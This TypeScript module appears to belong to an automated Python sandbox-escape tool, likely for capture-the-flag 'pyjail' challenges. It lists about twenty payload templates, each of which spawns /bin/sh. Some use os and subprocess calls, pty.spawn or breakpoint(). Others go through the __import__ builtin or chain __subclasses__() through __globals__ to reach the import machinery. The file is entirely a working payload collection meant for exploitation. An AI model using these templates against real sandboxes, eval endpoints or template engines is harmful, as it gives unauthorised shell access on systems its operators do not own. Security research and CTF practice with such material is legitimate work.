import type { Gadget } from '../types';

export const shellGadgets: Gadget[] = [
  // === Shell via os module ===
  {
    id: 'shell_os_system',
    description: 'os.system("/bin/sh") — simplest shell spawn',
    produces: 'shell',
    requires: { os: 'os_module' },
    template: '{os}.system("/bin/sh")',
    priority: 0,
  },
  {
    id: 'shell_os_popen',
    description: 'os.popen("/bin/sh") — shell via popen',
    produces: 'shell',
    requires: { os: 'os_module' },
    template: '{os}.popen("/bin/sh")',
    priority: 2,
  },
  {
    id: 'shell_os_execl',
    description: "os.execl('/bin/sh', 'sh') — replace process with shell",
    produces: 'shell',
    requires: { os: 'os_module' },
    template: "{os}.execl('/bin/sh', 'sh')",
    priority: 1,
  },
  {
    id: 'shell_os_execle',
    description: "os.execle('/bin/sh', 'sh', os.environ) — shell with env",
    produces: 'shell',
    requires: { os: 'os_module' },
    template: "{os}.execle('/bin/sh', 'sh', {os}.environ)",
    priority: 3,
  },
  {
    id: 'shell_os_execvp',
    description: "os.execvp('sh', ['sh']) — shell via PATH search",
    produces: 'shell',
    requires: { os: 'os_module' },
    template: "{os}.execvp('sh', ['sh'])",
    priority: 2,
  },

  // === Shell via subprocess module ===
  {
    id: 'shell_subprocess_call',
    description: "subprocess.call('/bin/sh', shell=True) — shell via call",
    produces: 'shell',
    requires: { subprocess: 'subprocess_module' },
    template: "{subprocess}.call('/bin/sh', shell=True)",
    priority: 2,
  },
  {
    id: 'shell_subprocess_popen',
    description: "subprocess.Popen('/bin/sh', shell=True).wait() — shell via Popen",
    produces: 'shell',
    requires: { subprocess: 'subprocess_module' },
    template: "{subprocess}.Popen('/bin/sh', shell=True).wait()",
    priority: 3,
  },
  {
    id: 'shell_subprocess_run',
    description: "subprocess.run('/bin/sh', shell=True) — shell via run",
    produces: 'shell',
    requires: { subprocess: 'subprocess_module' },
    template: "{subprocess}.run('/bin/sh', shell=True)",
    priority: 3,
  },

  // === Shell via pty module (pseudo-terminal) ===
  {
    id: 'shell_pty_spawn',
    description: "pty.spawn('/bin/sh') — pseudo-terminal shell",
    produces: 'shell',
    requires: { pty: 'pty_module' },
    template: "{pty}.spawn('/bin/sh')",
    priority: 3,
  },

  // === Shell via breakpoint() → pdb → shell ===
  {
    id: 'shell_breakpoint',
    description: 'breakpoint() — drops into pdb, then !/bin/sh',
    produces: 'shell',
    requires: {},
    template: 'breakpoint()',
    priority: 4,
  },

  // === Shell via subclass chain directly ===
  {
    id: 'shell_subclass_import_os_system',
    description: 'subclass → import os → system("/bin/sh") all from class_obj',
    produces: 'shell',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[40].__init__.__globals__['__builtins__']['__import__']('os').system('/bin/sh')",
    priority: 6,
  },

  // === Shell via one-liner (no pre-loaded module deps) ===
  {
    id: 'shell_one_liner_import_os_system',
    description: "builtins['__import__']('os').system('/bin/sh') — no os dep needed",
    produces: 'shell',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('os').system('/bin/sh')",
    priority: 4,
  },
  {
    id: 'shell_one_liner_import_subprocess_call',
    description: "builtins['__import__']('subprocess').call('/bin/sh', shell=True)",
    produces: 'shell',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('subprocess').call('/bin/sh', shell=True)",
    priority: 4,
  },
  {
    id: 'shell_one_liner_os_popen',
    description: "builtins['__import__']('os').popen('/bin/sh') — one-liner popen shell",
    produces: 'shell',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('os').popen('/bin/sh')",
    priority: 4,
  },
  {
    id: 'shell_one_liner_os_execl',
    description: "builtins['__import__']('os').execl('/bin/sh', 'sh') — one-liner execl shell",
    produces: 'shell',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('os').execl('/bin/sh', 'sh')",
    priority: 5,
  },
  {
    id: 'shell_one_liner_os_execvp',
    description: "builtins['__import__']('os').execvp('sh', ['sh']) — one-liner execvp shell",
    produces: 'shell',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('os').execvp('sh', ['sh'])",
    priority: 5,
  },
  {
    id: 'shell_one_liner_subprocess_run',
    description: "builtins['__import__']('subprocess').run('/bin/sh', shell=True) — one-liner subprocess.run shell",
    produces: 'shell',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('subprocess').run('/bin/sh', shell=True)",
    priority: 4,
  },
  {
    id: 'shell_one_liner_pty_spawn',
    description: "builtins['__import__']('pty').spawn('/bin/sh') — one-liner pty shell",
    produces: 'shell',
    requires: { builtins: 'builtins' },
    template: "{builtins}['__import__']('pty').spawn('/bin/sh')",
    priority: 5,
  },

  // === Shell via subclass chain (one-liner import from class_obj) ===
  {
    id: 'shell_subclass_import_os_popen',
    description: 'subclass → builtins → __import__ → os → popen — all from class_obj',
    produces: 'shell',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[40].__init__.__globals__['__builtins__']['__import__']('os').popen('/bin/sh')",
    priority: 7,
  },
  {
    id: 'shell_subclass_import_os_execl',
    description: 'subclass → builtins → __import__ → os → execl — all from class_obj',
    produces: 'shell',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[40].__init__.__globals__['__builtins__']['__import__']('os').execl('/bin/sh', 'sh')",
    priority: 7,
  },
  {
    id: 'shell_subclass_import_subprocess_popen',
    description: 'subclass → builtins → __import__ → subprocess → Popen — all from class_obj',
    produces: 'shell',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[40].__init__.__globals__['__builtins__']['__import__']('subprocess').Popen('/bin/sh', shell=True).wait()",
    priority: 7,
  },
  {
    id: 'shell_subclass_import_pty_spawn',
    description: 'subclass → builtins → __import__ → pty → spawn — all from class_obj',
    produces: 'shell',
    requires: { base: 'class_obj' },
    template: "{base}.__class__.__bases__[0].__subclasses__()[40].__init__.__globals__['__builtins__']['__import__']('pty').spawn('/bin/sh')",
    priority: 8,
  },
];
